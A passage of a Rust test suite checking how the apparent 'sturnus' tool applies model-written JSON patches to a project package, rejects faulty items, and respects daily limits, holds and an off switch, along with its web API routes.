                        "chars": [asked[0].0.chars().count(), 5], "n": 0, "changed": {}, "unsure": [], "note": "",
                        "dropped": [], "left": [], "held": [], "quiet": false, "failed": "the answer holds no JSON object",
                        "asked_at": NOW, "asked": 1});
    assert_eq!(x.events()[0]["body"], failed);
    assert_eq!(x.kept()["about"]["rev"], x.rev);
    let st = x.standing();
    assert_eq!(
        (st.state, st.why.as_str(), st.today),
        ("failed", "the answer holds no JSON object", 1)
    );
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    // (a broken one, and a model that does not answer, say so too)
    for (answer, why) in [
        (
            Ok("{\"format\": \"sturnus.package.patch/1\", \"parts\": {\"set\": [1,}}"),
            "the answer is no JSON: ",
        ),
        (
            Ok("{\"format\": \"sturnus.package.patch/1\", \"parts\": {"),
            "the answer holds no JSON object",
        ),
        (
            Err("it timed out"),
            "the model did not answer: it timed out",
        ),
        (Ok("[1, 2]"), "the answer holds no JSON object"),
        (
            Ok("{\"format\": \"sturnus.package/2\"}"),
            "the answer is no patch as its form says: `format` is not \"sturnus.package.patch/1\"",
        ),
    ] {
        match answer {
            Ok(a) => x.model.will(a),
            Err(e) => x.model.fails(e),
        }
        match step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap() {
            Stepped::Failed(b) => assert!(b["failed"].as_str().unwrap().starts_with(why), "{b}"),
            other => panic!("{other:?}"),
        }
    }
    assert_eq!(x.kept()["about"]["rev"], x.rev);

    // a patch that makes a package not as the format says, in something the patch did not set (a touched part taken
    // away that a part is still in): there is no item of the answer to leave out, and nothing is kept
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "parts": {"set": [{"id": "base", "does": "改了。"}], "drop": ["core"]}}"#);
    let Stepped::Failed(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap() else {
        panic!()
    };
    assert_eq!(
        b["failed"],
        "the package the patch makes is not as the format says: parts[core.rules]: `in` names 'core', which is no part"
    );
    assert_eq!(x.kept(), placed(&x.rev));

    // tried on the person's word, whatever failed before
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    assert_eq!(x.update(), Ok(()));
    assert_eq!(x.kept()["about"]["rev"], head);
    assert_eq!(x.events()[0]["body"]["note"], "档案不用改");
    assert_eq!(x.standing().state, "level");
    // (a person's step is refused when there is nothing to do)
    assert_eq!(
        x.update(),
        Err("档案已经是最新的（或者看不出落后多少）".to_string())
    );

    // failed again, then the head moves: tried again by the loop
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn c() {}\n");
    commit_all(&x.d, "C", NOW - DAY);
    x.model.will("没有");
    x.pack.pass();
    assert_eq!(x.standing().state, "failed");
    let n = x.model.asked().len();
    x.pack.pass();
    assert_eq!(x.model.asked().len(), n);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn d() {}\n");
    commit_all(&x.d, "D", NOW - 1000.0);
    assert_eq!(x.standing().state, "due");
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), n + 1);
    assert_eq!(x.kept()["about"]["rev"], x.head());
    // (a step done lets go of the state it failed at)
    assert!(x.pack.store.tried("m-proj").unwrap().is_none());
}

/// One item a model wrote wrongly does not throw the rest of its answer away: the item is left out and said in the
/// step's event, what hung on it goes with it at the next try, the parts it was about are marked not sure, and what
/// is left is kept. An entry that is not as a patch's form says is left out the same way.
#[test]
fn an_item_of_the_answer_that_has_a_fault_is_left_out_and_the_rest_is_kept() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    // (the page and the core both touched: the model may write either whole)
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    write(&x.d, "web/index.html", "<p>\n<b>\n");
    commit_all(&x.d, "More", NOW - 2.0 * DAY);
    let head = x.head();
    x.model.will(
        r#"{"format": "sturnus.package.patch/1",
            "parts": {"set": [{"id": "core", "does": "回答页面的请求，也算数。"},
                              {"id": "new", "kind": "module", "layer": "后端", "does": "新的，没有名字。"},
                              {"id": "web", "owns": ["一", "二", "三", "四", "五", "六", "七"]}]},
            "links": {"set": [{"id": "web>new:call", "what": "问新的"},
                              {"from": "core", "to": "db"},
                              {"id": "core>base:call", "what": "找路径和文件"}]},
            "features": {"set": [{"id": "f.new", "title": "新的功能", "does": "靠新的模块。", "state": "doing", "by": ["new", "core"]}]},
            "note": "一半对一半错"}"#,
    );
    let Stepped::Done(b) = step(&x.pack, &x.m(), x.model.as_ref(), NOW, true).unwrap() else {
        panic!()
    };
    assert_eq!(
        b["left"],
        json!([
            "`links.set[1]` names no link: it has no `from`, `to` and `kind`",
            "parts[web]: `owns` has 7 entries (at most 6)",
            "parts[new]: `title` is missing",
            "links[4]: `to` names 'new', which is no part",
            "features[f.new]: `by` names 'new', which is no part"
        ]),
        "{}",
        serde_json::to_string_pretty(&b).unwrap()
    );
    // (the parts what was left out was about, of those the package has: `new` is none of them)
    assert_eq!(b["unsure"], json!(["core", "db", "web"]));
    assert_eq!((b["failed"].as_str(), b["n"].as_i64()), (Some(""), Some(3)));
    let kept = x.kept();
    assert_eq!(kept["about"]["rev"], head);
    let part = |id: &str| {
        kept["parts"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["id"] == id)
            .cloned()
    };
    assert_eq!(part("core").unwrap()["does"], "回答页面的请求，也算数。");
    assert_eq!(part("new"), None);
    assert_eq!(part("web"), placed(&x.rev)["parts"][1].clone().into());
    assert_eq!(kept["features"], placed(&x.rev)["features"]);
    let link = |id: &str| {
        kept["links"]
            .as_array()
            .unwrap()
            .iter()
            .find(|l| sturnus_package::item_id("links", l) == id)
            .cloned()
    };
    assert_eq!(link("core>base:call").unwrap()["what"], "找路径和文件");
    assert_eq!(link("web>new:call"), None);
    assert_eq!(
        x.pack
            .store
            .unsure("m-proj")
            .unwrap()
            .keys()
            .collect::<Vec<_>>(),
        vec!["core", "db", "web"]
    );
}

#[test]
fn when_the_loop_takes_a_step_follows_the_setting_the_quiet_the_day_s_count_and_the_life() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let mut k = 0;
    let mut change = |at: f64| {
        k += 1;
        write(
            &x.d,
            "core/lib.rs",
            &format!("pub fn a() {{}}\npub fn n{k}() {{}}\n"),
        );
        commit_all(&x.d, &format!("N{k}"), at);
    };

    // level; then commits that have not stood long enough
    let st = x.standing();
    assert_eq!(
        (st.mode, st.per_day, st.today, st.state, st.next),
        ("follow", 6, 0, "level", 0.0)
    );
    change(NOW - 100.0);
    let st = x.standing();
    assert_eq!((st.state, st.next), ("waiting", NOW - 100.0 + auto::QUIET));
    x.pack.pass();
    assert!(x.model.asked().is_empty());
    // (stood long enough: due, and the pass takes it)
    x.at(NOW + 1000.0);
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!((x.model.asked().len(), x.standing().state), (1, "level"));

    // the day's count
    x.set("pack_per_day", json!(2));
    change(NOW);
    x.model.will(none);
    x.pack.pass();
    change(NOW + 10.0);
    let st = x.standing();
    assert_eq!((st.today, st.per_day, st.state), (2, 2, "spent"));
    // (of packages alone: what else asks whether the deck may spend on this project is not told no by it)
    assert_eq!(api::Packs::spend_why(&x.pack, "m-proj").unwrap(), None);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 2);
    // (the person's word goes past it, and counts)
    x.model.will(none);
    assert_eq!(x.update(), Ok(()));
    assert_eq!(x.pack.today("m-proj", NOW + 1000.0).unwrap(), 3);
    // (another day: the count begins again)
    change(NOW + 20.0);
    x.at(NOW + 2.0 * DAY);
    let st = x.standing();
    assert_eq!((st.today, st.state), (0, "due"));

    // off
    x.set("pack_auto", json!("off"));
    assert_eq!(x.standing().state, "off");
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 3);
    // (a package whose life is paused or retired is not kept current either)
    x.set("pack_auto", json!("follow"));
    x.pack
        .store
        .set_life("m-proj", "paused", "", "", "him", NOW)
        .unwrap()
        .unwrap();
    assert_eq!(x.standing().state, "off");
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 3);
    x.pack
        .store
        .set_life("m-proj", "live", "", "", "him", NOW)
        .unwrap()
        .unwrap();
    // (a step under way)
    x.pack.running.lock().unwrap().insert("m-proj".into());
    assert_eq!(x.standing().state, "running");
    assert_eq!(
        x.pack.update(&x.m()).unwrap(),
        Err("这件事的档案正在更新".to_string())
    );
    // (and said so whatever the setting: the person asks for a step with the updating off too)
    x.set("pack_auto", json!("off"));
    assert_eq!(x.standing().state, "running");
    x.set("pack_auto", json!("follow"));
    x.pack.running.lock().unwrap().clear();
    assert_eq!(x.standing().state, "due");
}

/// What the deck may spend is the person's to say: a project that is held takes no step, by the loop or on the
/// person's word; with packages switched off altogether none does; and the steps of all projects in a day have one
/// count over them, which only the person's own word goes past.
#[test]
fn a_project_held_takes_no_step_nor_any_with_packages_off_and_all_projects_share_a_day_s_count() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let mut k = 0;
    let mut change = |at: f64| {
        k += 1;
        write(
            &x.d,
            "core/lib.rs",
            &format!("pub fn a() {{}}\npub fn n{k}() {{}}\n"),
        );
        commit_all(&x.d, &format!("N{k}"), at);
    };
    change(NOW - 2000.0);
    assert_eq!(x.standing().state, "due");

    // held: said so, and no step is taken, whoever asks
    assert!(x.pack.store.hold("m-proj", true, "him", NOW).unwrap());
    assert!(!x.pack.store.hold("m-proj", true, "him", NOW).unwrap());
    assert_eq!(x.standing().state, "held");
    x.pack.pass();
    assert!(x.model.asked().is_empty());
    assert_eq!(
        x.pack.update(&x.m()).unwrap(),
        Err("这个项目暂停了分析和跟踪：先恢复".to_string())
    );
    assert!(x.model.asked().is_empty());
    assert_eq!(kinds(&x.events())[0].0, "hold");
    // (a step under way is said first, as it is with the updating off)
    x.pack.running.lock().unwrap().insert("m-proj".into());
    assert_eq!(x.standing().state, "running");
    x.pack.running.lock().unwrap().clear();
    assert!(x.pack.store.hold("m-proj", false, "him", NOW).unwrap());
    assert_eq!(x.standing().state, "due");

    // packages switched off altogether
    x.set("pack_on", json!(false));
    assert_eq!(x.standing().state, "shut");
    x.pack.pass();
    assert_eq!(
        x.pack.update(&x.m()).unwrap(),
        Err("项目档案已经整个关掉：先在总览页打开".to_string())
    );
    assert!(x.model.asked().is_empty());
    // (anything but a plain "off" leaves them on: a setting written by hand that is no yes or no)
    x.set("pack_on", json!("no"));
    assert_eq!(x.standing().state, "due");
    x.set("pack_on", json!(true));

    // one count for the steps of all projects in a day
    x.set("pack_all_per_day", json!(1));
    assert_eq!(x.pack.today_all(NOW).unwrap(), 0);
    x.model.will(none);
    x.pack.pass();
    assert_eq!(
        (x.model.asked().len(), x.pack.today_all(NOW).unwrap()),
        (1, 1)
    );
    change(NOW - 1000.0);
    let st = x.standing();
    // (its own count is not used up: it is the one over all of them that is)
    assert_eq!(
        (st.today, st.per_day, st.state, st.why.as_str()),
        (1, 6, "spent", "all")
    );
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    // (the person's word goes past it, and counts)
    x.model.will(none);
    assert_eq!(x.update(), Ok(()));
    assert_eq!(
        (x.model.asked().len(), x.pack.today_all(NOW).unwrap()),
        (2, 2)
    );
    // (another day: the count begins again)
    change(NOW - 950.0);
    x.at(NOW + DAY);
    assert_eq!(
        (x.pack.today_all(NOW + DAY).unwrap(), x.standing().state),
        (0, "due")
    );
}

/// A step that was reading the commits when the person held the project, or switched packages off, asks no model and
/// writes nothing; a step of the loop's own gives way when another's step used up the day meanwhile; a request that
/// has gone out is not called back, and counts. (Found in review: the switch was asked once, before the commits were
/// read.)
#[test]
fn a_step_asks_no_model_once_the_person_has_said_stop_however_far_it_had_come() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    // (a deck whose clock does something when it is read: a step reads it once, at the moment it would ask the model,
    // when the commits have been read. What the person does "meanwhile" is done exactly then)
    type Then = Box<dyn Fn() + Send + Sync>;
    let then: Arc<Mutex<Option<Then>>> = Arc::new(Mutex::new(None));
    let t = then.clone();
    let rec = Arc::new(
        sturnus_matters::Matters::new(x.book.clone(), Some(x.roots.clone()), None, None).unwrap(),
    );
    let pack = Pack::new(
        Store::open(x.book.clone()).unwrap(),
        Arc::new(Desk(rec)),
        Arc::new(move || {
            let f = t.lock().unwrap().take();
            if let Some(f) = f {
                f();
            }
            NOW
        }),
        x.model.clone(),
        x.cfg.clone(),
    );
    let m = pack.matter("m-proj").unwrap().unwrap();
    let meanwhile = |f: Then| *then.lock().unwrap() = Some(f);
    let untouched = || {
        assert!(x.model.asked().is_empty());
        assert!(kinds(&x.events()).iter().all(|k| k.0 != "auto"));
        assert_eq!(x.kept()["about"]["rev"], json!(x.rev));
    };

    // held while the commits were read: whoever asked for the step
    for asked in [false, true] {
        let store = pack.store.clone();
        meanwhile(Box::new(move || {
            store.hold("m-proj", true, "him", NOW).unwrap();
        }));
        assert_eq!(
            step(&pack, &m, x.model.as_ref(), NOW, asked).unwrap(),
            Stepped::Stood
        );
        assert!(then.lock().unwrap().is_none(), "the clock was not read");
        untouched();
        assert!(pack.store.hold("m-proj", false, "him", NOW).unwrap());
    }
    // packages switched off while the commits were read
    let cfg = x.cfg.clone();
    meanwhile(Box::new(move || {
        let mut set = serde_json::Map::new();
        set.insert("pack_on".into(), json!(false));
        cfg.set(set).unwrap();
    }));
    assert_eq!(
        step(&pack, &m, x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Stood
    );
    untouched();
    x.set("pack_on", json!(true));

    // the day's count over all projects used up meanwhile by another project's step: a step of the loop's own gives
    // way; the person's goes on, as it goes past the count at any time
    x.set("pack_all_per_day", json!(1));
    let book = x.book.clone();
    meanwhile(Box::new(move || {
        book.tx(|c| {
            c.execute(
                "INSERT INTO pk_events (matter, at, kind, by, body) VALUES ('m-other', ?, 'auto', 'sturnus', '{\"chars\": [5, 5]}')",
                [NOW],
            )?;
            Ok(())
        })
        .unwrap();
    }));
    assert_eq!(
        step(&pack, &m, x.model.as_ref(), NOW, false).unwrap(),
        Stepped::Stood
    );
    untouched();
    assert_eq!(pack.today_all(NOW).unwrap(), 1);
    x.model.will(none);
    assert!(matches!(
        step(&pack, &m, x.model.as_ref(), NOW, true).unwrap(),
        Stepped::Done(_)
    ));
    assert_eq!(
        (x.model.asked().len(), pack.today_all(NOW).unwrap()),
        (1, 2)
    );
    x.set("pack_all_per_day", json!(12));

    // a request that has gone out is not called back: the project held while the model answers, the answer is kept,
    // and it counts. The page says the step first, then that the project is held
    write(
        &x.d,
        "core/lib.rs",
        "pub fn a() {}\npub fn b() {}\npub fn c() {}\n",
    );
    commit_all(&x.d, "C", NOW - DAY);
    // (a little later by the clock: a step is known by the moment its model was asked)
    x.at(NOW + 5.0);
    let before = x.pack.today("m-proj", NOW).unwrap();
    x.model.hold(true);
    x.model.will(none);
    assert_eq!(x.pack.update(&x.m()).unwrap(), Ok(()));
    let began = std::time::Instant::now();
    // (the deck remembers the asking the moment before it asks)
    while x.pack.today("m-proj", NOW).unwrap() == before {
        assert!(
            began.elapsed().as_secs() < 30,
            "the step did not reach the model"
        );
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(x.pack.store.hold("m-proj", true, "him", NOW).unwrap());
    assert_eq!(x.standing().state, "running");
    let view = x.pack.pack_view("m-proj", false).unwrap().unwrap();
    assert_eq!(
        (&view["held"], &view["auto"]["state"], &view["behind"]),
        (&json!(true), &json!("running"), &Value::Null)
    );
    x.model.hold(false);
    while x.pack.running("m-proj") {
        assert!(began.elapsed().as_secs() < 30, "the step did not end");
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    let ev = x.events();
    assert_eq!(
        (kinds(&ev)[0].0.as_str(), &ev[0]["body"]["failed"]),
        ("auto", &json!(""))
    );
    assert_eq!(x.kept()["about"]["rev"], json!(x.head()));
    // (held: what the record says of today and of the last step is still said, and nothing of git)
    let view = x.pack.pack_view("m-proj", false).unwrap().unwrap();
    assert_eq!(
        (
            &view["auto"]["state"],
            &view["auto"]["today"],
            &view["auto"]["last"]["to"],
            &view["behind"],
            &view["facts"]
        ),
        (
            &json!("held"),
            &json!(before + 1),
            &json!(x.head()),
            &Value::Null,
            &Value::Null
        )
    );
}

/// The count over all projects is each project's own count added up: a step whose event alone is in the record (made
/// by a deck of before, which wrote no asking) and one whose asking alone is (its package dropped while the model
/// answered) are two.
/// (Found in review: the more of the two sums was taken, which is one.)
#[test]
fn the_count_over_all_projects_adds_up_what_each_project_counts() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    // (another project's step of today, in the record alone: the deck, started again since, remembers nothing of it)
    x.book
        .tx(|c| {
            c.execute(
                "INSERT INTO pk_events (matter, at, kind, by, body) VALUES ('m-other', ?, 'auto', 'sturnus', '{\"chars\": [5, 5]}')",
                [NOW - 60.0],
            )?;
            Ok(())
        })
        .unwrap();
    assert_eq!(x.pack.today_all(NOW).unwrap(), 1);
    // (this project's step: its package is dropped while the model answers, and no record of the step is written)
    let model = Meanwhile {
        store: x.pack.store.clone(),
        drop: true,
        answer: PATCH_ANSWER.into(),
        asked: Mutex::new(0),
    };
    step(&x.pack, &x.m(), &model, NOW, false).unwrap();
    assert_eq!(*model.asked.lock().unwrap(), 1);
    assert_eq!(
        x.pack
            .store
            .asked_since(NOW - DAY)
            .unwrap()
            .iter()
            .map(|a| a.matter.as_str())
            .collect::<Vec<_>>(),
        ["m-other"]
    );
    assert_eq!(
        (
            x.pack.today("m-proj", NOW).unwrap(),
            x.pack.today_all(NOW).unwrap()
        ),
        (1, 2)
    );
    x.set("pack_all_per_day", json!(2));
    assert!(x.pack.spent("m-proj", NOW).unwrap());
    x.set("pack_all_per_day", json!(3));
    assert!(!x.pack.spent("m-proj", NOW).unwrap());
}

/// A step is of the day its model was asked in: one the loop began late in a day, whose commits were read when the
/// day had turned, counts for the new day, in the deck that took the step and in one started after it. (Found in
/// review: it counted for the day before, and the new day had its whole count again.)
#[test]
fn a_step_counts_for_the_day_its_model_was_asked_in() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    write(&x.d, "core/lib.rs", "pub fn a() {}\npub fn b() {}\n");
    commit_all(&x.d, "B", NOW - 2.0 * DAY);
    x.at(NOW + DAY);
    x.model
        .will(r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#);
    assert!(matches!(
        step(&x.pack, &x.m(), x.model.as_ref(), NOW, false).unwrap(),
        Stepped::Done(_)
    ));
    let ev = x.events();
    assert_eq!(
        (&ev[0]["at"], &ev[0]["body"]["asked_at"]),
        (&json!(NOW), &json!(NOW + DAY))
    );
    let counts = |p: &Pack, at: f64| (p.today("m-proj", at).unwrap(), p.today_all(at).unwrap());
    assert_eq!(counts(&x.pack, NOW + DAY), (1, 1));
    // (a deck started again remembers nothing: the record alone says the same)
    let rec = Arc::new(
        sturnus_matters::Matters::new(x.book.clone(), Some(x.roots.clone()), None, None).unwrap(),
    );
    let again = Pack::new(
        Store::open(x.book.clone()).unwrap(),
        Arc::new(Desk(rec)),
        Arc::new(|| NOW + DAY),
        x.model.clone(),
        x.cfg.clone(),
    );
    assert_eq!(counts(&again, NOW + DAY), (1, 1));
    assert_eq!(counts(&again, NOW + 2.0 * DAY), (0, 0));
}

#[test]
fn a_daily_run_begins_after_its_hour_and_goes_on_until_there_is_nothing_more() {
    let _one = serial();
    let w = world();
    let x = set_up(&w);
    x.set("pack_auto", json!("daily"));
    let none = r#"{"format": "sturnus.package.patch/1", "note": "档案不用改"}"#;
    let (start, hour) = auto::day_of(NOW + 3.0 * DAY);
    let mut k = 0;
    let mut change = |at: f64| {
        k += 1;
        write(
            &x.d,
            "core/lib.rs",
            &format!("pub fn a() {{}}\npub fn n{k}() {{}}\n"),
        );
        commit_all(&x.d, &format!("N{k}"), at);
    };
    change(start - DAY);

    // before its hour: waiting for it
    x.at(start + 3600.0);
    let st = x.standing();
    assert_eq!((st.mode, st.state, st.next), ("daily", "waiting", hour));
    x.pack.pass();
    assert!(x.model.asked().is_empty());
    // after it: due, and taken
    x.at(hour + 60.0);
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 1);
    // (the run goes on while there is more)
    change(hour - 3600.0);
    assert_eq!(x.standing().state, "due");
    x.model.will(none);
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 2);
    // (level: the run ends; what comes after waits for the next day's hour)
    x.pack.pass();
    change(hour);
    x.at(hour + 3600.0);
    let st = x.standing();
    assert_eq!((st.state, st.next), ("waiting", auto::day_of(hour + DAY).1));
    x.pack.pass();
    assert_eq!(x.model.asked().len(), 2);
    x.at(auto::day_of(hour + DAY).1 + 60.0);
    assert_eq!(x.standing().state, "due");
}

// ---------- what the routes and the action say ----------

#[test]
fn the_answers_say_how_far_behind_and_how_it_is_kept_and_the_action_patches_updates_and_sets_the_mode()
 {
    use sturnus_deck::access::Access;
    use sturnus_deck::package::{Parts, plugin};
    use sturnus_deck::tailnet::NoTailnet;
    use sturnus_deck::web::{Req, Web};
    use sturnus_kernel::{Inject, plugin_fn};

    let _one = serial();
    let w = world();
    sturnus_matters::set_temp(&[]);
    let _temp = Temp;
    let (d, rev) = repo(&w);
    let key = s(&d);
    let bare = w.d.join("home/bare");
    std::fs::create_dir_all(&bare).unwrap();
    git(&bare, &["init", "-q", "-b", "main"], NOW);
    let book = Arc::new(Book::new(Some(&w.d.join("sessions.db"))).unwrap());
    let roots = Arc::new(sturnus_matters::Roots::new(
        Some(&s(&w.d.join("home"))),
        &[],
    ));
    let rec = Arc::new(
        sturnus_matters::Matters::new(book.clone(), Some(roots.clone()), None, None).unwrap(),
    );
    let proj = sturnus_matters::Matters::mid("repo", &roots.of(&key).unwrap());
    book.tx(|c| {
        for (id, kind, k, title, pos) in [
            (proj.as_str(), "repo", key.clone(), "", 1),
            ("m-bare", "repo", s(&bare), "", 2),
            ("m-hand", "hand", "1.0-ab".to_string(), "Notes", 3),
        ] {
            c.execute(
                "INSERT INTO matters (id, kind, key, title, pos, made) VALUES (?, ?, ?, ?, ?, 1)",
                rusqlite::params![id, kind, k, title, pos],
            )?;
        }
        Ok(())
    })
    .unwrap();
    let page = w.d.join("web");
    std::fs::create_dir_all(&page).unwrap();
    std::fs::write(page.join("index.html"), "<title>Sturnus</title>").unwrap();
    let web = Arc::new(Web::new(
        Arc::new(Access::open(&w.d.join("access.json")).unwrap()),
        Arc::new(NoTailnet),
        page,
    ));
    let cookie = format!(
        "deck={}",
        web.access.login(&web.access.token(), "browser").0.unwrap()
    );
    let model = Arc::new(Scripted::default());
    let conf = w.d.join("config.json");
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_time()
        .build()
        .unwrap();
    rt.block_on(sturnus_kernel::run(|root| async move {
        let ask = |method: &str, path: &str, body: Option<Value>, en: bool| {
            let mut h = vec![("Host", "127.0.0.1:7788"), ("Cookie", cookie.as_str()), ("X-Deck", "1")];
            if en {
                h.push(("X-Lang", "en"));
            }
            let mut req = Req::new(method, path, "127.0.0.1", &h);
            req.body = body.map(|b| b.to_string().into_bytes()).unwrap_or_default();
            let a = web.handle(&req);
            (a.status, serde_json::from_slice::<Value>(&a.body).unwrap_or(Value::Null))
        };
        let get = |path: &str| ask("GET", path, None, false).1;
        let post = |b: Value| ask("POST", "/api/pack", Some(b), false).1;
        let (book_, web_, desk, model_, conf_) =
            (book.clone(), web.clone(), Arc::new(Desk(rec.clone())), model.clone(), conf.clone());
        let below = plugin_fn("below", Inject::default(), move |ctx, _| {
            ctx.provide(api::CONFIG, Arc::new(Config::load_at(&conf_)))?;
            ctx.provide(api::MODELS, Arc::new(model_.clone() as Arc<dyn api::Model>))?;
            ctx.provide(api::STORE, book_.clone())?;
            ctx.provide(api::WEB, web_.clone())?;
            ctx.provide(api::MATTERS, Arc::new(desk.clone() as Arc<dyn api::Matters>))?;
            Ok(())
        });
        root.plugin(&below, Value::Null).unwrap().settled().await.unwrap();
        // (loaded quietly: its loop does not begin, and every step here is the test's own)
        let part = plugin(Parts { clock: Arc::new(|| NOW) });
        root.plugin(&part, sturnus_deck::part::quietly()).unwrap().settled().await.unwrap();

        // a package with what the second format added, put; then a commit after its rev
        let mut doc = placed(&rev);
        doc["deploys"][0]["host"] = json!("这台 Mac");
        doc["deploys"][0]["open"] = json!("点菜单栏的图标");
        assert_eq!(post(json!({"do": "put", "id": proj, "doc": doc, "by": "agent"}))["ok"], true);
        write(&d, "core/lib.rs", "pub fn a() {}\npub struct Old;\npub fn act() {}\n");
        let head = commit_all(&d, "Add act", NOW - 2.0 * DAY);

        let v = get(&format!("/api/pack?id={proj}"));
        assert_eq!(
            (&v["behind"], &v["auto"], &v["unsure"]),
            (
                &json!({"rev": rev, "known": true, "head": head, "commits": 1, "files": 1, "parts": {"core": 1},
                        "loose": [], "loose_n": 0, "since": NOW - 2.0 * DAY}),
                &json!({"mode": "follow", "per_day": 6, "today": 0, "state": "due", "next": 0.0, "why": "",
                        "last": null}),
                &json!({})
            )
        );
        // (a matter of no repository, and one with no package: neither behind nor kept current)
        for id in ["m-hand", "m-bare"] {
            let v = get(&format!("/api/pack?id={id}"));
            assert_eq!((&v["behind"], &v["auto"], &v["unsure"]), (&Value::Null, &Value::Null, &json!({})), "{id}");
        }
        let rows = get("/api/packs")["rows"].clone();
        let row = |id: &str| rows.as_array().unwrap().iter().find(|r| r["id"] == id).unwrap().clone();
        assert_eq!(
            (&row(&proj)["issues"], &row(&proj)["behind"], &row(&proj)["deploys"]),
            (
                &json!([3, 3]),
                &json!(1),
                &json!([{"id": "mac", "title": "这台 Mac", "kind": "service", "url": "http://127.0.0.1:7000",
                         "version": "0.1.0", "at": "2026-12-01", "host": "这台 Mac", "open": "点菜单栏的图标"}])
            )
        );
        assert_eq!((&row("m-bare")["issues"], &row("m-bare")["behind"]), (&Value::Null, &json!(0)));

        // a patch: laid over the kept package and put, answered as a put is
        let patch = json!({"format": "sturnus.package.patch/1", "issues": {"set": [{"id": "i.web", "state": "closed"}]}});
        assert_eq!(
            post(json!({"do": "patch", "id": proj, "patch": patch, "by": "agent-p"})),
            json!({"ok": true, "msg": "档案已更新：1 处变化", "id": proj, "n": 1,
                   "changed": {"about": false, "issues": {"added": [], "changed": ["i.web"], "removed": []}}})
        );
        assert_eq!(get(&format!("/api/pack?id={proj}"))["events"][0]["by"], "agent-p");
        // (by a folder of the repository; and the same again changes nothing)
        assert_eq!(
            post(json!({"do": "patch", "path": s(&d.join("core")), "patch": patch}))["msg"],
            "档案没有变化"
        );
        // (refused: a patch not as its form says, one that makes a bad package, a matter with no package)
        assert_eq!(
            post(json!({"do": "patch", "id": proj, "patch": {"format": "x", "parts": []}})),
            json!({"ok": false, "msg": "补丁不合格式（2 处），没有保存", "id": proj,
                   "faults": ["`format` is not \"sturnus.package.patch/1\"",
                              "`parts` is no object of `set`, `drop`, `order`"]})
        );
        assert_eq!(
            post(json!({"do": "patch", "id": proj, "patch": {"format": "sturnus.package.patch/1",
                                                              "issues": {"set": [{"id": "i.web", "kind": "bad"}]}}})),
            json!({"ok": false, "msg": "档案不合格式（1 处），没有保存", "id": proj,
                   "faults": ["issues[i.web]: kind 'bad'"]})
        );
        assert_eq!(
            post(json!({"do": "patch", "id": "m-bare", "patch": patch})),
            json!({"ok": false, "msg": "这件事还没有档案，补丁没有可以改的"})
        );
        assert_eq!(
            ask("POST", "/api/pack", Some(json!({"do": "patch", "id": "m-bare", "patch": patch})), true).1,
            json!({"ok": false, "msg": "This matter has no package yet for a patch to change"})
        );

        // a step now, as the person asks: answered at once, done on a thread of its own
        model.hold(true);
        model.will(PATCH_ANSWER);
        assert_eq!(
            post(json!({"do": "update", "id": proj})),
            json!({"ok": true, "msg": "开始更新档案", "id": proj})
        );
        // (while it is under way: no other, and the page says so)
        assert_eq!(post(json!({"do": "update", "id": proj})), json!({"ok": false, "msg": "这件事的档案正在更新"}));
        assert_eq!(get(&format!("/api/pack?id={proj}"))["auto"]["state"], "running");
        model.hold(false);
        let began = std::time::Instant::now();
        while get(&format!("/api/pack?id={proj}"))["auto"]["state"] == "running" {
            assert!(began.elapsed().as_secs() < 30, "the step did not end");
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        let v = get(&format!("/api/pack?id={proj}"));
        let last = v["events"][0]["body"].clone();
        assert_eq!((&last["to"], &last["n"], &last["failed"]), (&json!(head), &json!(4), &json!("")));
        let mut want_last = serde_json::Map::new();
        want_last.insert("at".into(), json!(NOW));
        want_last.extend(last.as_object().unwrap().clone());
        assert_eq!(
            (&v["behind"], &v["auto"], &v["unsure"]),
            (
                &json!({"rev": head, "known": true, "head": head, "commits": 0, "files": 0, "parts": {}, "loose": [],
                        "loose_n": 0, "since": 0.0}),
                &json!({"mode": "follow", "per_day": 6, "today": 1, "state": "level", "next": 0.0, "why": "",
                        "last": want_last}),
                &json!({"web": NOW})
            )
        );
        let rows = get("/api/packs")["rows"].clone();
        let row = rows.as_array().unwrap().iter().find(|r| r["id"] == proj.as_str()).unwrap();
        assert_eq!((&row["issues"], &row["behind"]), (&json!([1, 3]), &json!(0)));
        // (refused: nothing behind, no package, not a repository, no such matter)
        for (id, why) in [
